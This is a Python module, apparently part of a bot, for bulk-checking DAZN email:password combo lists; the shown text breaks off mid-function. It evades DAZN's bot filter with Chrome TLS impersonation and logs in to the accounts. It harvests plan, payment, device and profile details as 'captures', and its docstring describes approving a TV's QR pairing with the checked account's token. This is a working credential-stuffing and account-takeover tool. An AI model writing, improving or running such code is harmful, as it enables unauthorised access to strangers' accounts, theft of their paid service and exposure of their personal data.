"""DAZN checker + TV activation guidance (requests-only, no browser).

What is known (public sources + anonymous probes, 2026-12-13):
  - App sign-in endpoint (public config references):
    POST https://authentication-prod.ar.indazn.com/v5/SignIn
    Anonymous probe: GET -> 403 {"odata.error":{"code":135888,
    "Access denied - security policy breached"}} — DAZN's bot
    filter. Fix (2026-12-13, Mohamad: add TLS, requests-only):
    curl_cffi Chrome TLS impersonation is the PRIMARY transport
    (plain requests only as fallback if curl_cffi is missing).
    Anonymous proof: plain GET SignIn -> 403 security-policy in
    ~1.7s; curl_cffi impersonate="chrome" GET SignIn -> 404
    "Cannot GET /v5/SignIn" in ~1.9s (endpoint alive, POST-only,
    bot filter passed). A plain-requests POST can hang in that
    filter until ReadTimeout — that was the reported failure.
    Any remaining 403 security-policy is classified honestly
    as ``bot_blocked`` — never as wrong password.
  - Profile: GET https://user-profile.ar.indazn.com/v3/UserProfile
    (anonymous probe: 400 Bad Request — needs auth headers).
  - Subscriptions:
    GET https://subscriptions-service.ar.indazn.com/fe/v2/subscriptions
    (anonymous probe: 403 ALB permission — needs auth).
  - Web bundle (dazn.com/signin, fetched anonymously) references
    ott-authz-bff-prod.ar.indazn.com and a partner-token exchange
    POST /v1/authenticate returning {accessToken, identity.daznId}.
  - TV sign-in is QR-based: the TV shows a QR code, the phone
    opens dazn.com/signin and signs in; some TVs show a code.
  - Pairing endpoint identified 2026-12-13 from DAZN's own
    Business web bundle (builds.business.dazn.com app.js):
    "Pin and pair" — code is 6 numeric characters; the signed-in
    user approves with POST /authentication/euc1/v1/pinactivation
    body {"pin": "<6 digits>"} and an Authorization header
    (generated client: postPinActivation, serializer {pin}).
    The TV side creates the PIN via POST /v1|v2/pinpair
    {platform, deviceId, model} -> {pin, expiration}.
    Anonymous probe: GET https://cdn.prod.business.dazn.com
    /authentication/euc1/v1/pinactivation -> 405 (POST-only,
    endpoint alive on the prod host). Error strings in bundle:
    pinNotFound ("That pin isn't recognised"), sessionExpired.
    This is the DAZN-for-Business pairing service; whether a
    consumer DAZN TV PIN approves through the same service is
    NOT live-proven yet — success is only claimed on an explicit
    200/201/204 approval response, never assumed.
  - Consumer QR link format LEARNED 2026-12-13 from Mohamad's
    TV photo (decoded locally, token value never printed):
    https://www.dazn.com/signin/device/<32-hex device token>,
    no query params. Approval endpoint FOUND 2026-12-13 in
    DAZN's own signin chapter (anonymous fetch): route
    /signin/device/:secondScreenIdentifier renders the
    DevicePairing chunk, which (once signed in) calls
    devicePairingContext.secondScreenDeviceToken(
    {secondScreenIdentifier}) = POST
    serviceDictionary.get("SecondScreenDeviceToken", "v1")
    with payload {"secondScreenId": <id>} and the account
    auth token as Authorization: Bearer (service category
    "46"). The startup service dictionary
    (GET https://startup.core.indazn.com/v1/main/web
    ?Platform=web&LandingPageKey=generic, anonymous 200)
    resolves it to
    https://second-screen.ar.indazn.com/v1/subscribed/
    (v2 also listed; the web chapter uses v1). Before that
    the page GETs SecondScreenCampaignDetails v1 =
    https://second-screen.ar.indazn.com/v1/subscribe/
    oemdetails/<id> (platform/manufacture). Anonymous
    probes with a dummy id: OEM details -> 404
    {"code":"OEM_DETAILS_NOT_FOUND"}; POST subscribed/
    without auth -> 400 {"code":"MISSING_JWT"} (endpoint
    alive, JWT required, payload shape accepted). So the
    bot approves the QR directly with the checked
    account's Bearer token; success only on an explicit
    2xx approval response with no error body. The phone
    steps remain only as fallback after a failed attempt.
    Other non-PIN links return ``tv_not_proven`` with
    parameter names only (values never echoed).

Credentials are passed in by the caller (bot input / secure
route). They are never logged, stored on disk, or sent through
the scraped free-proxy pool (untrusted) — direct egress, or the
user's own CHECKER_PROXY when set. Tokens are never printed.
Capture fields are only filled from fields DAZN actually
returns; anything absent stays empty and renders as —.
"""
from __future__ import annotations

import io
import os
import re
import time
import zipfile
import urllib.parse
import uuid
from datetime import datetime, timezone

import streamcheck as sc
import uiformat

TIMEOUT = (10, 30)  # (connect, read) seconds
IMPERSONATE = "chrome"
MAX_ACCOUNTS_PER_CODE = 3
BULK_CAP = 500  # max accounts checked per /dazn bulk batch
STOP_VERDICTS = ("rate_limited", "bot_blocked", "captcha")
SIGNIN_URL = "https://authentication-prod.ar.indazn.com/v5/SignIn"
PROFILE_URL = "https://user-profile.ar.indazn.com/v3/UserProfile"
SUBSCRIPTIONS_URL = ("https://subscriptions-service.ar.indazn.com"
                     "/fe/v2/subscriptions")
SUBSCRIPTIONS_V1_URL = ("https://subscriptions-service.ar.indazn.com"
                        "/fe/v1/subscriptions")
# Real paths from DAZN's startup ServiceDictionary (2026-12-13):
# PaymentMethod is SINGULAR /fe/v1/payment-method (the old
# /fe/v2/payment-methods + /payment-history guesses 404'd on
# 45/45 live hits). Devices/UserDetails/Entitlements hosts are
# auth-gated (401 anonymous = alive).
PAYMENT_METHODS_URL = ("https://subscriptions-service.ar.indazn.com"
                       "/fe/v1/payment-method")
PAYMENT_HISTORY_URL = ("https://myaccount-payments-be-eu-central-1"
                       ".ar.indazn.com/v1/payments")
DEVICES_URL = "https://my-account-prod.ar.indazn.com/v2/devices"
USER_DETAILS_URL = "https://my-account-prod.ar.indazn.com/v1/user"
ENTITLEMENTS_URL = ("https://entitlement-users-service.ar.indazn.com"
                    "/v1/entitlements")
TV_SIGNIN_URL = "https://www.dazn.com/signin"
PINACTIVATION_URL = ("https://cdn.prod.business.dazn.com"
                     "/authentication/euc1/v1/pinactivation")
# Consumer TV QR approval (second-screen), from DAZN's own
# signin chapter + startup service dictionary (2026-12-13).
# The URL is re-resolved from the startup dictionary at
# runtime (like the web app) with this proven value as
# fallback if startup is unreachable.
SECOND_SCREEN_DEVICE_TOKEN_URL = (
    "https://second-screen.ar.indazn.com/v1/subscribed/")
SECOND_SCREEN_OEM_DETAILS_URL = (
    "https://second-screen.ar.indazn.com"
    "/v1/subscribe/oemdetails")
STARTUP_MAIN_URL = ("https://startup.core.indazn.com"
                    "/v1/main/web?Platform=web"
                    "&LandingPageKey=generic")
_second_screen_url_cache = {"url": None, "at": 0.0}
_TV_PARAM_KEYS = ("pin", "code", "pairingcode", "pairing_code",
                  "devicecode", "device_code", "activationcode",
                  "activation_code", "token", "pairingtoken",
                  "pairing_token", "deviceid", "device_id", "guid")

_UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
       "AppleWebKit/537.36 (KHTML, like Gecko) "
       "Chrome/137.0.0.0 Safari/537.36")

_EMAIL_RE = re.compile(r"^[^@\s:]+@[^@\s:]+\.[^@\s:]+$")


# ------------------------------------------------------------------ input
_CAPTURE_TAIL_RE = re.compile(
    r"\b(plan|country|premium|free|trial|expiry|expires|status|"
    r"member|payment|profile|device|checked|alive|hit)\b", re.I)


def _strip_capture_tail(rest):
    """Drop a trailing capture tail from a password candidate.

    Handles ``pass | Plan [Premium]`` and ``pass|Plan [Premium]``
    while keeping ':' (and a bare '|' with no capture markers)
    inside the password.
    """
    password = rest.split(" | ")[0].strip()
    if "|" in password:
        head, _, tail = password.partition("|")
        if head.strip() and (" " in tail or "[" in tail
                             or _CAPTURE_TAIL_RE.search(tail)):
            password = head.strip()
    return password.strip().strip('"').strip("'").strip()


def parse_dazn_line(line):
    text = (line or "").strip().strip(",;")
    if not text or "@" not in text:
        return None
    # strip list numbering / bullets: "1. a@b.co:pw", "- a@b.co:pw"
    text = re.sub(r"^\s*(?:\d{1,4}[.)]|[-*•])\s+", "", text)
    text = text.strip().strip('"').strip("'").strip()
    m = re.match(r"^([^\s:|]+@[^\s:|]+)\s*[:|]\s*(.+)$", text)
    if not m:
        return None
    email, rest = m.group(1).strip(), m.group(2).strip()
    if not _EMAIL_RE.match(email):
        return None
    password = _strip_capture_tail(rest)
    if not password:
        return None
    return {"email": email, "password": password}


def parse_dazn_accounts_detailed(data, cap=BULK_CAP):
    """Bulk parse -> {accounts, skipped, duplicates, capped, lines}.

    Accepts mail:pass / mail|pass, capture tails after '|',
    numbering/bullets; dedupes by email (first wins); caps the
    batch. Skipped/duplicate/capped are counts only — passwords
    are never echoed in any report.
    """
    if isinstance(data, (bytes, bytearray)):
        text = bytes(data).decode("utf-8", errors="replace")
    else:
        text = data or ""
    out, seen = [], set()
    skipped = duplicates = capped = lines = 0
    for line in text.splitlines():
        if not line.strip():
            continue
        lines += 1
        acc = parse_dazn_line(line)
        if not acc:
            skipped += 1
            continue
        key = acc["email"].lower()
        if key in seen:
            duplicates += 1
            continue
        seen.add(key)
        if len(out) >= cap:
            capped += 1
            continue
        out.append(acc)
    return {"accounts": out, "skipped": skipped,
            "duplicates": duplicates, "capped": capped,
            "lines": lines, "cap": cap}


def parse_dazn_accounts_bytes(data):
    """mail:pass lines from a .txt file -> [{email, password}]."""
    return parse_dazn_accounts_detailed(data)["accounts"]


def extract_dazn_code(text):
    """TV code or QR/signin link from a message, or None.

    Returns the full dazn.com link when one is pasted (the QR
    target carries the pairing state), else a 4-8 char code.
    """
    if not text:
        return None
    s = str(text).strip()
    m = re.search(r"https?://[^\s]*dazn\.com[^\s]*", s, re.I)
    if m:
        return m.group(0)
    compact = re.sub(r"[\s\-]+", "", s).upper()
    if 4 <= len(compact) <= 8 and compact.isalnum():
        return compact
    return None


# ------------------------------------------------------------------ http
def _session():
    """Chrome-TLS session (credentials never go through free pool).

    Primary: curl_cffi with Chrome impersonation (TLS/JA3 +
    HTTP2 fingerprint), requests-only, no browser. Fallback:
    plain requests if curl_cffi is unavailable. The user's own
    CHECKER_PROXY is honoured; otherwise the sandbox egress
    proxy from the environment is preserved so egress works.
    """
    # NOTE: do NOT override User-Agent on the curl_cffi path —
    # impersonation sets a matching Chrome UA; a mismatched UA
    # (Chrome/137 vs the impersonated fingerprint) triggers
    # DAZN's filter (403 code 135889, proven anonymously
    # 2026-12-13: bare impersonated GET -> 404, +UA137 -> 403).
    headers = {
        "Accept": "application/json",
        "Content-Type": "application/json",
        "Origin": "https://www.dazn.com",
        "Referer": "https://www.dazn.com/signin",
    }
    proxy = (os.environ.get("CHECKER_PROXY") or "").strip()
    try:
        from curl_cffi import requests as curl_requests
        s = curl_requests.Session(impersonate=IMPERSONATE)
        s.transport = "curl_cffi:%s" % IMPERSONATE
        s.impersonate = IMPERSONATE
    except Exception:
        import requests
        s = requests.Session()
        headers["User-Agent"] = _UA
        s.transport = "requests-plain"
        s.impersonate = None
    egress = proxy or (os.environ.get("HTTPS_PROXY")
                       or os.environ.get("https_proxy") or "").strip()
    if egress:
        try:
            s.proxies.update({"http": egress, "https": egress})
        except Exception:
            pass
        try:
            s.trust_env = False
        except Exception:
            pass
    s.headers.update(headers)
    return s


def _is_timeout(exc):
    name = type(exc).__name__.lower()
    return "timeout" in name or "timed out" in str(exc).lower()


def _request(s, method, url, **kw):
    """One retry on network timeout/connection error ONLY.

    Never retries an HTTP response (credential rejection,
    rate-limit, bot-block, captcha are returned as-is).
    """
    kw.setdefault("timeout", TIMEOUT)
    last = None
    for attempt in (1, 2):
        try:
            return getattr(s, method)(url, **kw)
        except Exception as exc:
            last = exc
            name = type(exc).__name__.lower()
            if attempt == 1 and (_is_timeout(exc)
                                 or "connection" in name
                                 or "curl" in name):
                continue
            raise
    raise last


def _json(resp):
    try:
        body = resp.json()
        return body if isinstance(body, (dict, list)) else {}
    except Exception:
        return {}


def _find(obj, keys, depth=0):
    """First value for any of ``keys`` (case-insensitive), recursive."""
    if depth > 6 or obj is None:
        return None
    wanted = {k.lower() for k in keys}
    if isinstance(obj, dict):
        for k, v in obj.items():
            if str(k).lower() in wanted and v not in (None, "", [], {}):
                return v
        for v in obj.values():
            got = _find(v, keys, depth + 1)
            if got not in (None, ""):
                return got
    elif isinstance(obj, list):
        for v in obj:
            got = _find(v, keys, depth + 1)
            if got not in (None, ""):
                return got
    return None


def classify_error(status, body_text):
    """(verdict, detail) for a failed DAZN auth/capture response."""
    text = (body_text or "").lower()
    if status == 429 or "too many" in text or "rate limit" in text:
        return "rate_limited", "DAZN rate-limited the request (HTTP %s)" % status
    if any(k in text for k in ("captcha", "recaptcha", "turnstile",
                               "verify you are human", "challenge")):
        return "captcha", "DAZN asked for a captcha/challenge (HTTP %s)" % status
    if status == 403 and ("security policy" in text
                          or "access denied" in text
                          or "135888" in text or "135889" in text):
        return ("bot_blocked",
                "DAZN bot filter blocked the request (HTTP 403, "
                "security policy) — this is NOT a wrong-password "
                "verdict; a Chrome TLS handshake / clean egress "
                "is needed")
    if any(k in text for k in ("restricted country", "not available in",
                               "geo", "territory", "region")):
        return "geo_blocked", "DAZN geo/territory restriction (HTTP %s)" % status
    if any(k in text for k in ("invalid credentials", "invalid email",
                               "invalid password", "incorrect password",
                               "wrong password", "authentication failed",
                               "invalid_grant", "user not found",
                               "account not found")):
        return "wrong_password", "DAZN rejected the email/password"
    if status in (401, 400):
        return ("login_rejected",
                "DAZN rejected the login (HTTP %s) — not proven to "
                "be a wrong password" % status)
    if status == 403:
        return "forbidden", "DAZN returned HTTP 403"
    return "failed", "DAZN returned HTTP %s" % status


# Token extraction. DAZN's real SignIn shape (public code +
# Mohamad's live 200-no-token check, 2026-12-13) is
# {"AuthToken": {"Token": "<jwt>", ...}, ...} — AuthToken is a
# CONTAINER object, not the token string. The old parser took
# the first matching key (the AuthToken dict), rejected it as
# non-string, and never looked inside. Extraction is now
# exhaustive: every token-like string anywhere in the JSON
# (any nesting, data/result/auth/identity wrappers), plus
# Authorization / X-*-Token headers and token-like Set-Cookie
# cookies, scored so access tokens beat refresh tokens.
_TOKEN_TIERS = {
    # normalized key -> tier (lower = preferred)
    "accesstoken": 0, "authorizationtoken": 0, "bearertoken": 0,
    "authtoken": 1, "authenticationtoken": 1, "sessiontoken": 1,
    "idtoken": 2, "jwt": 2, "authorization": 2, "bearer": 2,
    "token": 3, "accesstokenvalue": 3, "auth": 4,
    "refreshtoken": 9, "refresh": 9,
}
_TOKEN_EXCLUDE = ("tokentype", "tokenexpiry", "tokenexpires",
                  "expiry", "expires", "csrf", "xsrf", "captcha",
                  "pairing", "device", "verification", "otp",
                  "pin", "password", "secretquestion")


def _norm_key(key):
    return re.sub(r"[^a-z0-9]", "", str(key).lower())


def _clean_token(value):
    if not isinstance(value, str):
        return ""
    tok = value.strip().strip('"').strip("'")
    if tok.lower().startswith("bearer "):
        tok = tok[7:].strip()
    if len(tok) < 16 or any(c.isspace() for c in tok):
        return ""
    if "@" in tok or tok.lower().startswith(("http://", "https://")):
        return ""
    if tok.lower() in ("bearer", "basic", "null", "undefined"):
        return ""
    return tok


def _token_candidates(obj, path="", depth=0, out=None):
    """[(tier, -jwt_bonus, depth, path, token)] — values internal."""
    if out is None:
        out = []
    if depth > 8 or obj is None:
        return out
    if isinstance(obj, dict):
        for k, v in obj.items():
            nk = _norm_key(k)
            child = "%s.%s" % (path, k) if path else str(k)
            if isinstance(v, str) and nk in _TOKEN_TIERS and \
                    not any(x in nk for x in _TOKEN_EXCLUDE):
                tok = _clean_token(v)
                if tok:
                    jwt = 1 if tok.count(".") == 2 and \
                        tok.startswith("eyJ") else 0
                    # Token inside an AuthToken/auth container is
                    # DAZN's access token — boost it over a bare
                    # generic token elsewhere.
                    boost = 0
                    low = path.lower()
                    if nk == "token" and any(
                            x in low for x in ("authtoken", "auth",
                                               "access", "session")):
                        boost = -2
                    out.append((_TOKEN_TIERS[nk] + boost, -jwt,
                                depth, child, tok))
            # always recurse: containers (AuthToken:{Token:...})
            # and wrappers (data/result/auth/identity) alike
            _token_candidates(v, child, depth + 1, out)
    elif isinstance(obj, list):
        for i, v in enumerate(obj[:20]):
            _token_candidates(v, "%s[%d]" % (path, i),
                              depth + 1, out)
    return out


def _token_from(body, headers=None, text=""):
    cands = _token_candidates(body)
    # headers: Authorization / X-Auth-Token / X-Access-Token etc.
    try:
        items = list((headers or {}).items())
    except Exception:
        items = []
    for name, value in items:
        nk = _norm_key(name)
        if nk in ("authorization", "xauthtoken", "xaccesstoken",
                  "xsessiontoken", "authtoken", "accesstoken"):
            tok = _clean_token(str(value))
            if tok:
                cands.append((0, 0, 0, "header:%s" % name, tok))
        elif nk == "setcookie":
            for part in str(value).split(","):
                if "=" not in part:
                    continue
                cname, _, cval = part.partition("=")
                cn = _norm_key(cname)
                if any(x in cn for x in ("token", "auth",
                                         "session", "jwt")) and \
                        not any(x in cn for x in _TOKEN_EXCLUDE):
                    tok = _clean_token(cval.split(";")[0])
                    if tok:
                        cands.append((4, 0, 0,
                                      "cookie:%s" % cname.strip(),
                                      tok))
    if not cands and text:
        # last resort: a bare JWT in a non-JSON / wrapped body
        m = re.search(r"eyJ[A-Za-z0-9_\-]{10,}\."
                      r"[A-Za-z0-9_\-]{10,}\."
                      r"[A-Za-z0-9_\-]{5,}", text)
        if m:
            cands.append((5, -1, 0, "body:jwt", m.group(0)))
    if not cands:
        return ""
    cands.sort(key=lambda c: (c[0], c[1], c[2], c[3]))
    return cands[0][4]


def response_shape(body, headers=None):
    """Key paths + value types/lengths ONLY — never values.

    Recorded on a 200-no-token response so the next live check
    maps the exact shape without leaking credentials/tokens.
    """
    rows = []

    def walk(obj, path, depth):
        if len(rows) >= 80 or depth > 6:
            return
        if isinstance(obj, dict):
            if not obj:
                rows.append("%s:object(0)" % (path or "$"))
            for k, v in obj.items():
                walk(v, "%s.%s" % (path, k) if path else str(k),
                     depth + 1)
        elif isinstance(obj, list):
            rows.append("%s:list(%d)" % (path or "$", len(obj)))
            if obj:
                walk(obj[0], path + "[0]", depth + 1)
        elif isinstance(obj, str):
            rows.append("%s:str(%d)" % (path, len(obj)))
        elif isinstance(obj, bool):
            rows.append("%s:bool" % path)
        elif isinstance(obj, (int, float)):
            rows.append("%s:number" % path)
        elif obj is None:
            rows.append("%s:null" % path)
        else:
            rows.append("%s:%s" % (path, type(obj).__name__))

    walk(body, "", 0)
    try:
        names = [str(k) for k in (headers or {}).keys()]
    except Exception:
        names = []
    if names:
        rows.append("headers:[%s]" % ",".join(sorted(names)[:20]))
    return "; ".join(rows) if rows else "empty"


def login_dazn(email, password, session=None):
    """Requests-only DAZN sign-in. Returns a result dict.

    {ok, verdict, detail, token, identity} — token is for the
    caller's in-memory use only and must never be logged/shown.
    One retry on network timeout only; never on an HTTP
    rejection / rate-limit / bot-block.
    """
    s = session or _session()
    payload = {"Email": email, "Password": password,
               "DeviceId": str(uuid.uuid4())}
    transport = getattr(s, "transport", "unknown")
    try:
        r = _request(s, "post", SIGNIN_URL, json=payload)
    except Exception as exc:
        if _is_timeout(exc):
            return {"ok": False, "verdict": "network_timeout",
                    "detail": ("DAZN sign-in timed out twice "
                               "(connect 10s/read 30s, transport "
                               "%s) — the password was NOT tested. "
                               "Next step: retry once in the bot; "
                               "if it repeats, the egress/IP is "
                               "being tarpitted and a clean egress "
                               "is needed." % transport),
                    "token": "", "identity": {}}
        return {"ok": False, "verdict": "network",
                "detail": ("network error (%s, transport %s) — "
                           "the password was NOT tested"
                           % (type(exc).__name__, transport)),
                "token": "", "identity": {}}
    body = _json(r)
    headers = getattr(r, "headers", None) or {}
    token = _token_from(body, headers=headers, text=r.text or "")
    if 200 <= r.status_code < 300 and token:
        return {"ok": True, "verdict": "success", "detail": "",
                "token": token,
                "identity": body if isinstance(body, dict) else {}}
    if 200 <= r.status_code < 300 and not token:
        shape = response_shape(body, headers)
        return {"ok": False, "verdict": "no_token",
                "detail": ("DAZN answered %d but no auth token was "
                           "found in the response. Response shape "
                           "(keys/types only, no values): %s"
                           % (r.status_code, shape)),
                "token": "", "identity": {}, "shape": shape}
    verdict, detail = classify_error(r.status_code, r.text or "")
    return {"ok": False, "verdict": verdict, "detail": detail,
            "token": "", "identity": {}}


# ---------------------------------------------------------------- capture
def _mask_payment(value):
    """Mask a payment identifier: keep brand/type + last 4 only."""
    if value in (None, ""):
        return None
    text = str(value).strip()
    digits = re.sub(r"\D", "", text)
    if "@" in text:  # PayPal-style masked email
        local, _, domain = text.partition("@")
        return "%s***@%s" % (local[:2], domain)
    if len(digits) >= 4 and digits == re.sub(r"[\s\-•*]", "", text):
        # card-like or a bare last4: never show more than last4
        return "•••• %s" % digits[-4:]
    return text


def _fmt_date(value):
    if value in (None, ""):
        return None
    if isinstance(value, (int, float)):
        ts = value / 1000.0 if value > 10_000_000_000 else value
        try:
            return datetime.fromtimestamp(
                ts, tz=timezone.utc).strftime("%Y-%m-%d")
        except Exception:
            return str(value)
    text = str(value).strip()
    m = re.match(r"(\d{4}-\d{2}-\d{2})", text)
    return m.group(1) if m else text


def _days_left(date_text):
    if not date_text:
        return None
    try:
        dt = datetime.strptime(str(date_text)[:10], "%Y-%m-%d")
        return (dt.date() - datetime.now(timezone.utc).date()).days
    except Exception:
        return None


def _mask_email(value):
    if not value or "@" not in str(value):
        return value
    local, _, domain = str(value).partition("@")
    return "%s***@%s" % (local[:2], domain)


def _mask_phone(value):
    if value in (None, ""):
        return None
    text = str(value).strip()
    digits = re.sub(r"\D", "", text)
    if len(digits) < 4:
        return "***"
    prefix = "+" + digits[:2] if text.startswith("+") else ""
    return "%s *** *** %s" % (prefix, digits[-2:])


def _scalar(value):
    """Flatten dict/list capture values to display text (no secrets)."""
    if value in (None, ""):
        return None
    if isinstance(value, bool):
        return value
    if isinstance(value, dict):
        for k in ("name", "title", "label", "code", "id", "type",
                  "value"):
            v = _find(value, (k,))
            if v not in (None, "") and not isinstance(
                    v, (dict, list)):
                return v
        return None
    if isinstance(value, list):
        parts = [str(_scalar(v)) for v in value
                 if _scalar(v) not in (None, "")]
        return ", ".join(parts[:8]) if parts else None
    return value


def _as_bool(value):
    if isinstance(value, bool):
        return value
    if isinstance(value, str):
        low = value.strip().lower()
        if low in ("true", "yes", "1", "active", "enabled", "set"):
            return True
        if low in ("false", "no", "0", "inactive", "disabled",
                   "not set", "none"):
            return False
    if isinstance(value, (int, float)):
        return bool(value)
    return value


def _find_list(sources, keys):
    """First non-empty list stored under any of ``keys``."""
    wanted = {k.lower() for k in keys}
    def walk(obj, depth=0):
        if depth > 6 or obj is None:
            return None
        if isinstance(obj, dict):
            for k, v in obj.items():
                if str(k).lower() in wanted and isinstance(v, list) \
                        and v:
                    return v
            for v in obj.values():
                got = walk(v, depth + 1)
                if got:
                    return got
        elif isinstance(obj, list):
            for v in obj:
                got = walk(v, depth + 1)
                if got:
                    return got
        return None
    for src in sources:
        got = walk(src)
        if got:
            return got
    return []


def _extra_list(extra, marker_keys):
    """Top-level list body from an extra endpoint, if it looks
    like the wanted collection (marker key in first dict)."""
    wanted = {k.lower() for k in marker_keys}
    for e in extra:
        if isinstance(e, list) and e and isinstance(e[0], dict):
            if {str(k).lower() for k in e[0]} & wanted:
                return e
    return []


def dazn_capture(email, identity, profile, subscriptions, *extra,
                 subscription_state=None):
    """EVERYTHING-available capture from whatever DAZN returned.

    Sources: sign-in identity, UserProfile, subscriptions, plus
    optional extra endpoint bodies (payment methods/history).
    Deep-find parsing survives shape differences; missing fields
    stay None and render as —; nothing is invented. Email/phone
    masked, payment last4 only, tokens/passwords never copied.
    Field names audited 2026-12-13 against DAZN help/My Account
    pages (plan, next billing, payment method/history, devices,
    profile age/gender/phone, home location, display language)
    and public checker captures (currentPlan.id tier_*, period,
    nextPaymentDate, currency, paymentMethod type, register date,
    email verified, autoRenew).
    """
    cap = {"email": email, "email_masked": _mask_email(email),
           "checked_at": time.strftime("%Y-%m-%d %H:%M UTC",
                                       time.gmtime())}
    extras = [e or {} for e in extra]
    src = [profile or {}, subscriptions or {}, identity or {}] + extras

    # Classify extra endpoint bodies by shape. Live 2026-12-13:
    # devices body ({devices:[{name:"macOS",status:"Active",
    # brand:"dazn",registrationDate,...}]}) was polluting plan/
    # status/payment/member-since via deep-find, marking Frozen
    # free accounts "Premium / macOS / Active". Device and user
    # bodies must never feed subscription/payment fields.
    def _keys_of(obj):
        return {str(k).lower() for k in obj} \
            if isinstance(obj, dict) else set()

    device_bodies, user_bodies, pay_bodies, sub_bodies = [], [], [], []
    for e in extras:
        ks = _keys_of(e)
        if "devices" in ks or (isinstance(e, list) and e and
                               isinstance(e[0], dict) and
                               {"devicetype", "platform"} &
                               _keys_of(e[0])):
            device_bodies.append(e)
        elif ks & {"viewerid", "usercountrycode", "myaccountstatus",
                   "salesforceid", "zuoraaccountid", "firstname",
                   "lastname", "country", "language", "timezone",
                   "pausescheduled", "accountcancelled",
                   "contentportability"}:
            user_bodies.append(e)
        elif ks & {"paymentmethod", "paymenthistory", "payments",
                   "transactions", "invoices", "ppvpurchases",
                   "purchases"}:
            pay_bodies.append(e)
        elif ks & {"subscriptions", "currentplan", "planname",
                   "entitlements", "features"}:
            sub_bodies.append(e)
        # message-only bodies ({"message": "currently ON
        # development"}) and empty entitlements carry no capture
        # fields and are ignored for plan/payment purposes.

    def pick(*keys):
        for obj in src:
            v = _find(obj, keys)
            if v not in (None, ""):
                return v
        return None

    def spick(sub, *keys):
        # subscription fields: sub object + subscription-shaped
        # extras only — never devices/user/payment bodies.
        for obj in [sub] + sub_bodies:
            v = _find(obj, keys)
            if v not in (None, ""):
                return v
        return None

    def paypick(sub, *keys):
        # payment fields: sub object + payment-shaped extras.
        for obj in [sub] + pay_bodies:
            v = _find(obj, keys)
            if v not in (None, ""):
                return v
        return None

    def ppick(*keys):
        # profile/identity/user fields only (never devices or
        # subscription plan names/tier ids).
        for obj in [profile or {}, identity or {}] + user_bodies:
            v = _find(obj, keys)
            if v not in (None, ""):
                return v
        return None

    # ---- account / profile
    cap["name"] = _scalar(ppick("fullName", "displayName"))
    if not cap["name"]:
        # shallow top-level "name" only — a nested profile/device
        # name must not become the account holder's name
        for obj in (profile or {}, identity or {}):
            if isinstance(obj, dict):
                for k, v in obj.items():
                    if str(k).lower() == "name" and isinstance(
                            v, str) and v:
                        cap["name"] = v
                        break
            if cap["name"]:
                break
    first = _scalar(ppick("firstName", "givenName"))
    last = _scalar(ppick("lastName", "surname", "familyName"))
    cap["first_name"], cap["last_name"] = first, last
    if not cap["name"] and (first or last):
        cap["name"] = " ".join(str(x) for x in (first, last) if x)
    elif cap["name"] and last and str(last) not in str(cap["name"]):
        cap["name"] = "%s %s" % (cap["name"], last)
    cap["username"] = _scalar(ppick("username", "userName", "nickname"))
    cap["account_id"] = _scalar(ppick(
        "daznId", "ViewerId", "viewerId", "userId", "customerId",
        "accountId", "identityId"))
    cap["email_verified"] = _as_bool(ppick(
        "emailVerified", "isEmailVerified", "emailIsVerified"))
    cap["phone"] = _mask_phone(ppick(
        "phone", "phoneNumber", "mobile", "mobileNumber",
        "telephone"))
    cap["phone_verified"] = _as_bool(ppick(
        "phoneVerified", "isPhoneVerified", "mobileVerified"))
    dob = ppick("dateOfBirth", "birthDate", "dob")
    cap["dob_year"] = (str(_fmt_date(dob))[:4]
                       if dob not in (None, "") else None)
    cap["age"] = _scalar(ppick("age"))
    cap["age_verified"] = _as_bool(ppick(
        "ageVerified", "isAgeVerified", "identityVerified",
        "isIdentityVerified"))
    cap["gender"] = _scalar(ppick("gender", "sex"))
    cap["country"] = _scalar(ppick(
        "UserCountryCode", "country", "countryCode",
        "registrationCountry", "signupCountry", "market",
        "territory"))
    cap["home_location"] = _scalar(ppick(
        "homeLocation", "homeCountry", "residenceCountry",
        "location"))
    cap["language"] = _scalar(ppick(
        "UserLanguageLocaleKey", "displayLanguage", "language",
        "locale", "preferredLanguage"))
    cap["timezone"] = _scalar(ppick(
        "UserTimeZoneSidKey", "timezone", "timeZone", "tz"))
    cap["currency"] = _scalar(ppick("currency", "currencyCode"))
    city = _scalar(ppick("city", "town"))
    region = _scalar(ppick("region", "state", "province"))
    postcode = _scalar(ppick("postcode", "postalCode", "zipCode"))
    cap["address_area"] = ", ".join(str(x) for x in (
        city, region,
        ("%s***" % str(postcode)[:2]) if postcode else None) if x) \
        or None
    cap["created"] = _fmt_date(ppick(
        "createdAt", "registrationDate", "registerDate",
        "memberSince", "dateCreated", "signupDate", "joinedAt"))
    cap["last_login"] = _fmt_date(ppick(
        "lastLogin", "lastLoginAt", "lastSignIn", "lastActiveAt"))
    cap["account_status"] = _scalar(ppick(
        "MyAccountStatus", "accountStatus", "userStatus",
        "accountState", "status", "Status"))
    if cap["phone_verified"] is None and ppick(
            "phoneNumberVerifiedAt"):
        cap["phone_verified"] = True
    cap["suspended"] = _as_bool(ppick(
        "suspended", "isSuspended", "blocked", "isBlocked"))
    if str(cap["account_status"] or "").lower() in (
            "frozen", "suspended", "blocked"):
        cap["suspended"] = True
    elif cap["suspended"] is None and cap["account_status"]:
        cap["suspended"] = False
    if not cap["account_status"]:
        # sign-in Result e.g. SignedInInactive (live shape)
        cap["account_status"] = _scalar(ppick("Result"))
    cap["two_factor"] = _as_bool(ppick(
        "twoFactorEnabled", "twoFactor", "mfaEnabled", "has2fa"))
    cap["login_provider"] = _scalar(ppick(
        "loginProvider", "authProvider", "socialProvider",
        "identityProvider", "provider"))
    if str(cap["login_provider"]).lower() in (
            "dazn", "email", "password", "direct"):
        cap["login_provider"] = "Email/password"
    cap["parental_pin"] = _as_bool(ppick(
        "parentalPinSet", "hasParentalPin", "parentalControlPin",
        "pinSet"))
    cap["marketing_emails"] = _as_bool(ppick(
        "DaznEmailMarketing", "AllEmails", "marketingEmails",
        "marketingOptIn", "emailMarketing",
        "newsletterSubscribed", "marketingPreferences"))
    cap["favourite_teams"] = _scalar(ppick(
        "favouriteTeams", "favoriteTeams", "followedTeams",
        "favourites", "favorites"))
    cap["favourite_sports"] = _scalar(ppick(
        "favouriteSports", "favoriteSports", "followedSports",
        "preferredSports"))

    # ---- subscriptions (all of them, strongest-looking first)
    subs = _find_list(src, ("subscriptions", "userSubscriptions",
                            "memberships"))
    if not subs and isinstance(subscriptions, list):
        # DAZN may return a bare top-level list — the old code
        # dropped it, emptying every plan field (5/45 live hits
        # had subscriptions ok but all plan rows blank).
